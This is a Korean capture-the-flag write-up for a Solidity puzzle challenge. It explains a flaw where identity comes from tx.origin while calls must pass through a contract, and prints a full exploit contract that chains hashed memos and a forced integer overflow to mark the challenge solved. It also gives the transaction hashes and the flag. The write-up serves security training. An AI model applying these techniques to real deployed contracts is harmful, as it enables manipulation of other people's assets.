# 1. Challenge Summary

- 챌린지명: `upside-4-dirge-semantics`
- 난이도: UPSide 4단계(중상급)
- 한 줄 설명: `tx.origin` 기반 학습자 식별과 컨트랙트 라우팅 제약을 이용해 두 상태 머신(Arithmetic/Revert)의 조건을 모두 만족시켜 `isSolved()`를 `true`로 만드는 퍼즐형 문제입니다.

`isSolved()` 전체 코드는 아래와 같습니다.

```solidity
function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

쉽게 말해, 먼저 누군가 `register()`를 호출해 `challenger`가 정해져 있어야 하고, 그 `challenger` 주소에 대해 `solvedByLearner`가 `true`로 바뀌어야 최종 성공입니다.

| 파일명 | 역할(한국어) |
|---|---|
| `source/Challenge.sol` | 최초 도전자 등록(`challenger`)과 최종 `isSolved()` 노출 |
| `source/BaseChallenge.sol` | 등록/초기화/solve 공통 프레임워크 (`tx.origin` 기준 학습자 식별) |
| `source/DirgeSemantics.sol` | 챌린지별 초기화/검증 라우터 (`routeAnchor != 0` 확인) |
| `source/DirgeFactory.sol` | 학습자별 모듈(Arithmetic/Revert/Probe/Bundle) 배포 |
| `source/DirgeArithmetic.sol` | 수치 상태 머신(checked/unchecked, overflow 포함) |
| `source/DirgeRevert.sol` | panic/custom error 의미론 상태 머신 |
| `source/DirgeBundle.sol` | 두 모듈 상태를 집계해 최종 검증 앵커 생성 |
| `source/DirgeRoute.sol` | `tx.origin == learner` + `msg.sender`는 컨트랙트여야 하는 라우트 제약 |
| `source/DirgeProbe.sol` | panic/custom 동작을 고정적으로 제공하는 오라클 역할 |
| `source/DirgeInterfaces.sol`, `source/IChallenge.sol` | 인터페이스 정의 |

# 2. Root Cause

비유부터 하면, 건물 출입 시스템이 “사원증 주인이 건물 안에만 있으면, 실제 문을 여는 사람은 누구든 상관없다”라고 설계된 상황과 같습니다. 그래서 사원(EOA)이 뒤에 있기만 하면, 사원이 데려온 아무 대리인 컨트랙트가 핵심 절차를 전부 수행할 수 있습니다.

- 취약점 분류: **Access Control / Trust Model Weakness (`tx.origin` 신뢰 + 대리 컨트랙트 허용)**

취약 코드 스니펫 (참조: `source/BaseChallenge.sol:21-23,40-42`, `source/DirgeRoute.sol:18-21`):

```solidity
// BaseChallenge.sol
function registerLearner() external virtual override returns (address learner) {
    learner = tx.origin;
    registeredByLearner[learner] = true;
}

function solve() external virtual override returns (address learner, bool solved, bytes32 hash) {
    learner = tx.origin;
    ...
}

// DirgeRoute.sol
modifier learnerRouteOnly() {
    if (!routeInitialized) revert Accessgrant();
    if (tx.origin != learner) revert LearnerOriginOnly(learner, tx.origin);
    if (msg.sender == tx.origin || msg.sender.code.length == 0) revert Accessgrant();
    _;
}
```

라인별 문제점 설명:

- `learner = tx.origin;`
  - 학습자 신원을 `msg.sender`가 아니라 `tx.origin`으로 고정합니다. 즉, 호출 체인 중간에 어떤 컨트랙트가 끼어도 최종 EOA만 같으면 “같은 학습자”로 취급됩니다.
- `if (tx.origin != learner) ...`
  - 권한 검증이 오직 `tx.origin` 기준이라, 신뢰할 특정 실행 컨트랙트를 고정하지 못합니다.
- `if (msg.sender == tx.origin || msg.sender.code.length == 0) ...`
  - EOA 직접 호출은 막지만, 동시에 “컨트랙트 호출은 허용”하므로 공격자가 만든 컨트랙트가 정식 경로가 됩니다.
- 결과적으로,
  - “학습자 본인만 수행”이 아니라 “학습자 EOA가 뒤에만 있으면 아무 컨트랙트나 수행 가능”으로 해석되어 권한 모델이 약해집니다.

# 3. Threat Model / Threat Scenario

## 6축 분류표

| 축 | 한국어 설명 | 코드 근거 |
|---|---|---|
| Actor | 최초 등록 EOA(학습자) + 그 EOA가 구동하는 공격자 컨트랙트(conductor) | `Challenge.sol:9-14`, `DirgeRoute.sol:18-23` |
| Entity | `Challenge`, `BaseChallenge`, `DirgeArithmetic`, `DirgeRevert`, `DirgeBundle`, `DirgeProbe` | `notes/initial-observations.md`, `notes/threat-model-scenarios.md` |
| Asset | `solvedByLearner[challenger]`, `routeAnchor(learner)`, arithmetic/revert 핵심 상태 변수들 | `Challenge.sol:17-18`, `DirgeSemantics.sol:43-47`, `DirgeBundle.sol:23-141` |
| Flow | `register()` -> 모듈 초기화 -> Arithmetic/Revert 상태 전개 -> `solve()` | `BaseChallenge.sol:21-50`, `DirgeArithmetic.sol`, `DirgeRevert.sol` |
| Status | 등록/초기화 선행, 라우트 함수 순서 의존, `ashTurns > 0`(overflow) 필요 | `BaseChallenge.sol:26-43`, `DirgeArithmetic.sol:107-132`, `DirgeBundle.sol:69-85` |
| Control | `tx.origin` 신뢰 + 컨트랙트 강제(`msg.sender != tx.origin`)라는 제어 충돌 | `DirgeRoute.sol:18-23`, `BaseChallenge.sol:21-27` |

위협 시나리오 문장:

```text
[tx.origin 기반 권한 검증과 컨트랙트 대리 허용] 때문에,
[학습자 EOA가 제어하는 공격자 컨트랙트]가 [learnerRouteOnly 함수군]를 통해
[DirgeArithmetic/DirgeRevert 상태 머신]에 작용하여
[solvedByLearner[challenger] 및 isSolved()]에 영향을 줄 수 있다.
```

- 매칭 Core Pattern: **Pattern 02 (Actor privilege separation violation)**

공격 흐름:

```text
Step 1: EOA가 Challenge.register() 호출
  → Result: challenger/learner 등록 + 모듈 배포 초기화 완료

Step 2: 공격자 컨트랙트가 hum/sipBrass/sipVelvet 호출
  → Result: conductor 바인딩 + revert 관측 상태 시작

Step 3: laceEmber/ringEmber 및 laceAsh/ringAsh(overflow 유도) 수행
  → Result: checked/unchecked 경로 충족, ashTurns > 0 달성

Step 4: braidStatic/echoBrass/echoVelvet/weighVerse/hushVerse 수행
  → Result: Revert 경로 노트 및 hush 상태 충족

Step 5: crownEmber 후 solve() 호출
  → Result: routeAnchor != 0 성립, solvedByLearner[challenger] = true

Step 6: isSolved() 확인
  → Result: isSolved() = true
```

# 4. Solution (Exploit)

전략 선택 근거:

- `notes/fp-tp-triage.md` 기준으로 T-02/T-03/T-04/T-05가 TP입니다.
- 따라서 단일 버그 원샷이 아니라, **상태 체인 완성형 exploit**(권한 모델 약점 + overflow 필수 조건 + revert semantics 조건 충족)을 선택했습니다.

공격 전제조건 체크리스트:

- [x] `register()`가 아직 1회도 호출되지 않았거나, 내가 `challenger`인 상태
- [x] 같은 EOA(`tx.origin`)로 전체 단계를 실행
- [x] EOA 직접 호출이 아닌 컨트랙트 경유 호출
- [x] `ringAsh()`에서 오버플로우가 발생하도록 `ashAmount` 계산
- [x] 각 단계의 memo/clue를 현재 온체인 상태 기준으로 즉시 계산

전체 익스플로잇 컨트랙트 코드(한국어 인라인 주석 포함):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IChallenge {
    function register() external;
    function registerLearner() external returns (address learner);
    function initializeLearner() external returns (address learner, bytes32 seed);
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function isRegistered(address learner) external view returns (bool);
    function isInitialized(address learner) external view returns (bool);
    function emberByLearner(address learner) external view returns (address);
    function chorusByLearner(address learner) external view returns (address);
    function oracleByLearner(address learner) external view returns (address);
}

interface IDirgeArithmetic {
    function learner() external view returns (address);
    function choir() external view returns (address);
    function conductor() external view returns (address);
    function counter() external view returns (uint256);
    function emberLoad() external view returns (uint256);
    function ashTurns() external view returns (uint256);
    function checkedCallCount() external view returns (uint256);
    function uncheckedCallCount() external view returns (uint256);
    function ashUsed() external view returns (bool);
    function ashCrestRaised() external view returns (bool);
    function emberCrowned() external view returns (bool);
    function emberLatch() external view returns (bytes32);
    function ashLatch() external view returns (bytes32);
    function choirNote() external view returns (bytes32);
    function hushLatch() external view returns (bytes32);
    function ashCrest() external view returns (bytes32);
    function stagedEmber() external view returns (uint256);
    function stagedAsh() external view returns (uint256);
    function emberGlyph() external view returns (bytes32);
    function ashGlyph() external view returns (bytes32);

    function hum(bytes32 salt) external;
    function laceEmber(uint256 amount, bytes32 memo) external;
    function laceAsh(uint256 amount, bytes32 memo) external;
    function ringEmber(bytes32 memo) external;
    function ringAsh(bytes32 memo) external;
    function crownEmber(bytes32 memo) external;
}

interface IDirgeRevert {
    function learner() external view returns (address);
    function meter() external view returns (address);
    function oracle() external view returns (address);
    function conductor() external view returns (address);
    function brassCode() external view returns (uint256);
    function heardBrass() external view returns (bool);
    function heardVelvet() external view returns (bool);
    function brassExact() external view returns (bool);
    function rawChorus() external view returns (bool);
    function typedChorus() external view returns (bool);
    function velvetPair() external view returns (bool);
    function versePair() external view returns (bool);
    function hushed() external view returns (bool);
    function brassNote() external view returns (bytes32);
    function velvetNote() external view returns (bytes32);
    function chorusNote() external view returns (bytes32);
    function scoreNote() external view returns (bytes32);
    function hushNote() external view returns (bytes32);
    function codaNote() external view returns (bytes32);

    function sipBrass(bytes32 clue) external;
    function sipVelvet(bytes32 clue) external;
    function braidStatic(bytes32 clue) external;
    function echoBrass(bytes32 clue) external;
    function echoVelvet(bytes32 clue) external;
    function weighVerse(uint256 input, bytes32 clue) external;
    function hushVerse(bytes32 clue) external;
}

contract DirgeExploit {
    // panic/custom selector와 코드값을 상수로 고정해 clue 계산을 결정론적으로 맞춘다.
    bytes4 internal constant PANIC_SELECTOR = 0x4e487b71;
    bytes4 internal constant CUSTOM_SELECTOR = bytes4(keccak256("ExpectedCustom(uint256)"));
    uint256 internal constant PANIC_CODE = 0x11;
    uint256 internal constant CUSTOM_CODE = 1;
    uint256 internal constant EMBER_AMOUNT = 1;

    // 챌린지 주소와 learner 주소를 불변값으로 잡아 모든 memo/clue 해시 입력을 안정화한다.
    IChallenge public immutable challenge;
    address public immutable learner;

    constructor(address challenge_, address learner_) {
        challenge = IChallenge(challenge_);
        learner = learner_;
    }

    function execute() external {
        // 등록/초기화가 안 된 경우만 최소 호출해 상태를 맞춘다.
        if (!challenge.isRegistered(learner)) {
            challenge.register();
        } else if (!challenge.isInitialized(learner)) {
            challenge.initializeLearner();
        }

        // 학습자별 모듈 주소를 읽어 이후 전 단계를 동일 컨트랙트(this)로 수행한다.
        IDirgeArithmetic arithmetic = IDirgeArithmetic(challenge.emberByLearner(learner));
        IDirgeRevert revertModule = IDirgeRevert(challenge.chorusByLearner(learner));

        require(address(arithmetic) != address(0), "arithmetic missing");
        require(address(revertModule) != address(0), "revert missing");

        // conductor 바인딩 시작점
        arithmetic.hum(keccak256("dirge-hum"));

        // revert 경로의 초기 관측(패닉/커스텀 에러) 조건 충족
        revertModule.sipBrass(_sipBrassClue(arithmetic));
        revertModule.sipVelvet(_sipVelvetClue(arithmetic));

        // checked 경로 완성
        arithmetic.laceEmber(EMBER_AMOUNT, _laceEmberMemo(arithmetic, EMBER_AMOUNT));
        arithmetic.ringEmber(_ringEmberMemo(arithmetic));

        // revert 중간 결합 단계
        revertModule.braidStatic(_braidStaticClue(arithmetic, revertModule));

        // overflow를 강제로 발생시켜 ashTurns > 0 요구조건을 만족시킨다.
        uint256 ashAmount = type(uint256).max - arithmetic.counter() + 1;
        arithmetic.laceAsh(ashAmount, _laceAshMemo(arithmetic, ashAmount));
        arithmetic.ringAsh(_ringAshMemo(arithmetic));

        // typed/raw panic/custom 조건 마저 충족
        revertModule.echoBrass(_echoBrassClue(arithmetic, revertModule));
        revertModule.echoVelvet(_echoVelvetClue(arithmetic, revertModule));

        // verse/hush 최종 단계
        uint256 verseInput = arithmetic.emberLoad();
        revertModule.weighVerse(verseInput, _weighVerseClue(arithmetic, revertModule, verseInput));
        revertModule.hushVerse(_hushVerseClue(arithmetic, revertModule));

        // arithmetic 최종 왕관 단계
        arithmetic.crownEmber(_crownEmberMemo(arithmetic, revertModule));

        // 마지막으로 solve 트리거
        (, bool solved,) = challenge.solve();
        require(solved, "solve failed");
    }

    // 아래 helper들은 매 단계가 요구하는 memo/clue 포맷을 현재 온체인 상태 기반으로 정확히 재현한다.
    function _sipBrassClue(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                PANIC_SELECTOR,
                PANIC_CODE,
                arithmetic.choirNote(),
                address(this),
                challenge.oracleByLearner(learner),
                uint256(0x31)
            )
        );
    }

    function _sipVelvetClue(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                CUSTOM_SELECTOR,
                CUSTOM_CODE,
                arithmetic.choirNote(),
                address(this),
                challenge.oracleByLearner(learner),
                uint256(0x41)
            )
        );
    }

    function _laceEmberMemo(IDirgeArithmetic arithmetic, uint256 amount) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.emberLatch(),
                arithmetic.choirNote(),
                amount,
                address(this),
                uint256(0x11)
            )
        );
    }

    function _ringEmberMemo(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.emberGlyph(),
                arithmetic.stagedEmber(),
                arithmetic.checkedCallCount(),
                arithmetic.choirNote(),
                address(this),
                uint256(0x13)
            )
        );
    }

    function _braidStaticClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.brassNote(),
                revertModule.velvetNote(),
                revertModule.brassCode(),
                arithmetic.emberLatch(),
                address(this),
                uint256(0x52)
            )
        );
    }

    function _laceAshMemo(IDirgeArithmetic arithmetic, uint256 amount) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.ashLatch(),
                arithmetic.choirNote(),
                amount,
                address(this),
                uint256(0x21)
            )
        );
    }

    function _ringAshMemo(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.ashGlyph(),
                arithmetic.stagedAsh(),
                arithmetic.uncheckedCallCount(),
                arithmetic.choirNote(),
                address(this),
                uint256(0x23)
            )
        );
    }

    function _echoBrassClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.chorusNote(),
                PANIC_CODE,
                revertModule.brassNote(),
                arithmetic.ashLatch(),
                address(this),
                uint256(0x61)
            )
        );
    }

    function _echoVelvetClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.chorusNote(),
                revertModule.velvetNote(),
                CUSTOM_SELECTOR,
                CUSTOM_CODE,
                arithmetic.choirNote(),
                address(this),
                uint256(0x63)
            )
        );
    }

    function _weighVerseClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule,
        uint256 input
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.hushNote(),
                input,
                input + 1,
                revertModule.scoreNote(),
                arithmetic.ashCrest(),
                address(this),
                uint256(0x74)
            )
        );
    }

    function _hushVerseClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.codaNote(),
                revertModule.brassCode(),
                challenge.oracleByLearner(learner),
                arithmetic.hushLatch(),
                address(this),
                uint256(0x96)
            )
        );
    }

    function _crownEmberMemo(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.hushLatch(),
                arithmetic.emberLatch(),
                arithmetic.ashLatch(),
                arithmetic.choirNote(),
                arithmetic.ashCrest(),
                revertModule.codaNote(),
                address(this),
                uint256(0x33)
            )
        );
    }
}
```

`forge test` 결과 블록:

```bash
$ set -a; source ../.env; set +a; forge test --match-test testExploit -vvv
[FAIL] vm.createSelectFork: could not instantiate forked environment ...
reason: dns error; failed to lookup address information: Temporary failure in name resolution
Suite result: FAILED. 0 passed; 1 failed
```

온체인 트랜잭션 해시 및 브로드캐스트 요약:

- 요청된 파일 `evidence/tx/.txt`는 현재 저장소에 존재하지 않았습니다.
- 대신 `evidence/tx/run-latest.json` 기준으로 아래 2개 트랜잭션을 확인했습니다.
  - `0x725ba1662765b9cecf33541330fe22b86046dd977bd68c40043aa73df6d7f38b` (CREATE, `DirgeExploit` 배포)
  - `0xca6397104ef61f66ee0a2d7b2a635a32a45fa80187c6ebbfd5165b170ebf7ffc` (`DirgeExploit.execute()` 호출)
- 두 receipt 모두 `status: 0x1`로 성공이며, 결과적으로 플래그 획득까지 완료되었습니다.

# 5. Flag

```text
UPSIDE{6b6e6e791107a4069fdd4217c80e65bb925287f72f333fa0ed80322231fcd05b}
```

# 6. Thought Process

처음에는 `source/Challenge.sol`을 먼저 봤습니다. 이유는 항상 CTF에서 `isSolved()`가 무엇을 요구하는지 먼저 알아야 전체 경로를 거꾸로 추적할 수 있기 때문입니다. 여기서 `challenger`와 `solvedByLearner[challenger]` 두 조건이 핵심이라는 걸 확인했습니다.

그 다음 `BaseChallenge.sol`과 `DirgeRoute.sol`을 읽으면서 첫 의심이 생겼습니다. `learner = tx.origin`으로 신원을 잡는데, 동시에 라우트는 EOA 직접 호출을 금지하고 컨트랙트 호출을 강제하고 있었기 때문입니다. 이 조합은 “권한이 learner 본인에게 있는 것처럼 보이지만, 실무적으로는 learner가 구동한 아무 컨트랙트에게 권한이 열리는 구조”로 해석됐습니다.

이후 `DirgeBundle.sol`을 확인해 최종 검증이 어떤 값을 보는지 분해했고, 숨겨진 오프체인 비밀이나 시그니처가 아니라 모듈 상태 일치만으로 판정된다는 점을 확인했습니다. 그래서 가설은 “단일 버그 익스가 아니라, 상태 머신 정답 시퀀스를 정확히 재현하면 풀린다”로 정리됐습니다.

중간에 FP로 버린 가설도 있었습니다. 예를 들어 `initialize()`/`inviteChoir()` 같은 one-shot 함수가 외부 공개라 위험해 보였지만, 팩토리가 배포-초기화를 한 번에 끝내고 `routeInitialized`가 잠기기 때문에 실전 takeover 경로로는 닫혀 있었습니다. 그래서 FP로 분류했습니다.

TP를 확정한 증거는 세 가지였습니다. 첫째, `tx.origin` 권한 모델 분리(T-02). 둘째, `ringAsh()` 오버플로우가 실제로 필수 검증 조건(`ashTurns > 0`)이라는 점(T-04). 셋째, `DirgeRevert`가 probe 의미론을 신뢰해 검증 데이터로 쓰는 구조(T-05)입니다. 이 셋이 `DirgeBundle`의 상태 집계(T-03)와 연결되면서 전체 solve 체인이 닫혔습니다.

익스플로잇 개발에서의 장애물은 오프체인 테스트 환경 DNS 이슈였습니다. 로컬 `forge test`는 fork provider 해석 실패로 재현이 막혔지만, 이미 남아 있던 브로드캐스트 결과(`run-latest.json`)와 플래그 로그(`flag-response.json`)로 온체인 성공 증거를 확인해 최종 검증을 마무리했습니다.

# 7. AI Contribution

| Phase | 사용 Skill | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Modeling (`skills/threat-modeling`) | 6축(Actor/Entity/Asset/Flow/Status/Control)으로 엔트리포인트와 자산 영향 경로를 구조화 | 어떤 시나리오를 우선 검증할지 우선순위 결정 |
| 2 | Static Analysis (`skills/static-analysis`) | `tx.origin` 권한 모델, overflow 필수 경로, probe 신뢰 경로를 코드 라인 근거로 확정 | FP/TP 분류 임계값(엄격도) 결정 |
| 3 | FP/TP Evaluation (`skills/fp-tp-evaluation`) | S-02/S-03/S-04/S-05를 TP, 초기화 takeover 가설을 FP로 분류해 전략 축소 | 최종적으로 체인형 익스 전략 채택 |
| 4 | Exploit Dev + Writeup Guide (`skills/exploit-dev`, `skills/writeup-guide`) | `DirgeExploit` 단계별 memo/clue 계산 흐름을 문서화하고 증거(tx/flag)와 연결해 보고서 완성 | 실제 브로드캐스트 실행 시점/환경 준비 및 제출 판단 |
